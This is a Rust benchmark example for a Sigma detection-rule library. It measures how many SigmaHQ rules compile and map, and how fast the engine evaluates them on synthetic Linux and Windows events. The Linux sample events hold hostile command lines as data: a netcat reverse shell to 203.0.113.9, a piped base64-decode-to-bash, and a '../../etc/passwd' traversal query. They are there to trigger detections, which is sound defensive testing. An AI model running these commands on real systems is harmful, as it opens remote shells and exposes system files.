//! Measures a SigmaHQ release against the library: how many rules compile, map and are on
//! by default, and how many events a second the engine takes with them.
//!
//! `cargo run --release -p secops-sigma --example measure -- <sigma_all_rules.zip> [events]`

use secops_core::Event;
use secops_sigma::{FieldMapping, Library, ListQuery};
use std::time::Instant;
use time::OffsetDateTime;

fn ev(kind: &str, action: &str, fields: &[(&str, &str)], message: &str) -> Event {
    let mut e = Event::new("agent", "web1", message);
    e.kind = kind.into();
    e.action = Some(action.into());
    e.user = Some("www-data".into());
    for (k, v) in fields {
        e.fields.insert((*k).into(), (*v).into());
    }
    e
}

/// A Linux estate's mix: mostly process and network telemetry, some file, DNS, HTTP and logs.
fn sample() -> Vec<Event> {
    let mut out = Vec::new();
    let procs = [
        ("/usr/bin/bash", "bash -c ls -la /var/www"),
        ("/usr/bin/curl", "curl -s https://updates.example/check"),
        ("/usr/bin/python3", "python3 /opt/app/manage.py runserver"),
        ("/usr/bin/systemctl", "systemctl status nginx"),
        ("/usr/bin/base64", "base64 -d /tmp/x | bash"),
        ("/usr/bin/nc", "nc -e /bin/sh 203.0.113.9 4444"),
        ("/usr/bin/sudo", "sudo -u root id"),
        ("/usr/sbin/sshd", "sshd: alice [priv]"),
    ];
    for (exe, cmd) in procs {
        out.push(ev(
            "edr.process",
            "process_start",
            &[
                ("process.executable", exe),
                ("process.command_line", cmd),
                ("process.parent.executable", "/usr/bin/bash"),
                ("process.cwd", "/home/alice"),
                ("process.pid", "4242"),
            ],
            "process started",
        ));
    }
    for port in ["443", "4444", "22", "53"] {
        let mut e = ev(
            "edr.network",
            "connection_open",
            &[
                ("process.executable", "/usr/bin/curl"),
                ("destination.port", port),
                ("network.direction", "outbound"),
            ],
            "connection",
        );
        e.dst_ip = Some("203.0.113.9".into());
        out.push(e);
    }
    for path in [
        "/etc/sudoers.d/90-x",
        "/tmp/payload.sh",
        "/var/www/html/index.php",
    ] {
        out.push(ev(
            "edr.file",
            "file_create",
            &[("file.path", path)],
            "file",
        ));
    }
    for name in [
        "updates.example",
        "a1b2c3d4e5.tunnel.example",
        "pool.ntp.example",
    ] {
        out.push(ev(
            "ndr.dns",
            "dns",
            &[("dns.question.name", name), ("dns.question.type", "A")],
            "dns query",
        ));
    }
    for (path, query) in [
        ("/index.php", "id=1"),
        ("/cgi-bin/x", "cmd=../../etc/passwd"),
    ] {
        out.push(ev(
            "ndr.http",
            "http",
            &[
                ("url.path", path),
                ("url.query", query),
                ("http.request.method", "GET"),
                ("user_agent.original", "curl/8.0"),
            ],
            "GET request",
        ));
    }
    let mut s = Event::new(
        "syslog",
        "web1",
        "Failed password for root from 203.0.113.9 port 50022 ssh2",
    );
    s.kind = "sshd".into();
    s.source = "syslog".into();
    out.push(s);
    let mut a = Event::new(
        "syslog",
        "web1",
        "type=EXECVE msg=audit(1700000000.1:42): argc=3 a0=\"bash\" a1=\"-c\" a2=\"id\"",
    );
    a.kind = "kv".into();
    a.source = "syslog".into();
    a.fields.insert("type".into(), "EXECVE".into());
    a.fields.insert("a0".into(), "bash".into());
    out.push(a);
    let mut c = Event::new("syslog", "web1", "(root) CMD (run-parts /etc/cron.hourly)");
    c.kind = "syslog".into();
    c.source = "syslog".into();
    c.process = Some("CRON".into());
    out.push(c);
    out
}

/// A Windows host's mix: every event log fixture of `secops-winlog` (Sysmon,
/// Security, System, PowerShell, Defender), normalized as the server does.
fn windows_sample() -> Vec<Event> {
    let dir = concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/../secops-winlog/tests/fixtures/xml"
    );
    let mut names: Vec<_> = std::fs::read_dir(dir)
        .expect("winlog fixtures")
        .filter_map(|e| e.ok().map(|e| e.path()))
        .collect();
    names.sort();
    names
        .iter()
        .filter_map(|p| {
            let we = secops_winlog::parse_xml(&std::fs::read_to_string(p).ok()?).ok()?;
            let mut e = we.to_raw_event();
            e.host = "WS-FIN-07".into();
            secops_winlog::normalize(&mut e);
            Some(e)
        })
        .collect()
}

fn eps(lib: &Library, events: &[Event], rounds: usize) -> (f64, usize) {
    let start = Instant::now();
    let mut alerts = 0;
    for _ in 0..rounds {
        for e in events {
            alerts += lib.evaluate(e).len();
        }
    }
    let n = rounds * events.len();
    (n as f64 / start.elapsed().as_secs_f64(), alerts)
}

fn main() {
    let mut args = std::env::args().skip(1);
    let path = args.next().expect("usage: measure <archive> [events]");
    let total: usize = args.next().and_then(|n| n.parse().ok()).unwrap_or(200_000);
    let bytes = std::fs::read(&path).expect("archive readable");
    let conn = rusqlite::Connection::open_in_memory().expect("sqlite");
    let lib = Library::open(conn, FieldMapping::builtin()).expect("library");
    let t = Instant::now();
    let r = lib
        .import(&bytes, &path, "measure", OffsetDateTime::now_utc())
        .expect("import");
    println!("import: {:.2}s", t.elapsed().as_secs_f64());
    println!(
        "files {} rules {} compiled {} mapped {} enabled_by_default {} failed {} duplicates {}",
        r.files,
        r.rules,
        r.compiled,
        r.mapped,
        r.enabled_by_default,
        r.failed.len(),
        r.duplicates.len()
    );
    let mut reasons: std::collections::BTreeMap<String, usize> = Default::default();
    for u in &r.unsupported {
        for p in &u.problems {
            let key: String = p.split(": ").last().unwrap_or(p).chars().take(90).collect();
            *reasons.entry(key).or_default() += 1;
        }
    }
    println!("unsupported rules: {}", r.unsupported.len());
    for u in &r.unsupported {
        println!("  {} {}", u.id, u.title);
    }
    let mut reasons: Vec<_> = reasons.into_iter().collect();
    reasons.sort_by_key(|r| std::cmp::Reverse(r.1));
    for (k, n) in reasons.iter().take(15) {
        println!("  {n:5}  {k}");
    }
    println!("unmapped logsources (top 10):");
    for c in r.unmapped_logsources.iter().take(10) {
        println!("  {:5}  {}", c.count, c.name);
    }
    println!("unmapped fields in mapped logsources (top 10):");
    for c in r.unmapped_fields.iter().take(10) {
        println!("  {:5}  {}", c.count, c.name);
    }
    for f in r.failed.iter().take(5) {
        println!("failed: {} {}", f.path, f.error);
    }

    let events = sample();
    let win = windows_sample();
    let rounds = total.div_ceil(events.len());
    let win_rounds = total.div_ceil(win.len().max(1));
    let (rate, alerts) = eps(&lib, &events, rounds);
    let s = lib.stats();
    println!(
        "default set ({} rules enabled): {:.0} events/s over {} events, {} alerts",
        s.enabled,
        rate,
        rounds * events.len(),
        alerts
    );
    let (rate, alerts) = eps(&lib, &win, win_rounds);
    println!(
        "  windows mix ({} kinds of record): {:.0} events/s over {} events, {} alerts",
        win.len(),
        rate,
        win_rounds * win.len(),
        alerts
    );

    let mapped = lib.matching_ids(&ListQuery {
        state: "ok".into(),
        ..ListQuery::default()
    });
    lib.set_enabled_many(&mapped, Some(true), "measure", OffsetDateTime::now_utc())
        .expect("enable mapped");
    let (rate, alerts) = eps(&lib, &events, rounds);
    println!(
        "every mapped rule ({} enabled): {:.0} events/s, {} alerts",
        lib.stats().enabled,
        rate,
        alerts
    );
    let (rate, alerts) = eps(&lib, &win, win_rounds);
    println!("  windows mix: {rate:.0} events/s, {alerts} alerts");

    let all = lib.matching_ids(&ListQuery::default());
    lib.set_enabled_many(&all, Some(true), "measure", OffsetDateTime::now_utc())
        .expect("enable all");
    let rounds = (total / 10).div_ceil(events.len());
    let (rate, alerts) = eps(&lib, &events, rounds);
    println!(
        "every compiled rule, unmapped ones included ({} enabled): {:.0} events/s, {} alerts",
        lib.stats().enabled,
        rate,
        alerts
    );
    let (rate, alerts) = eps(&lib, &win, (total / 10).div_ceil(win.len().max(1)));
    println!("  windows mix: {rate:.0} events/s, {alerts} alerts");
}
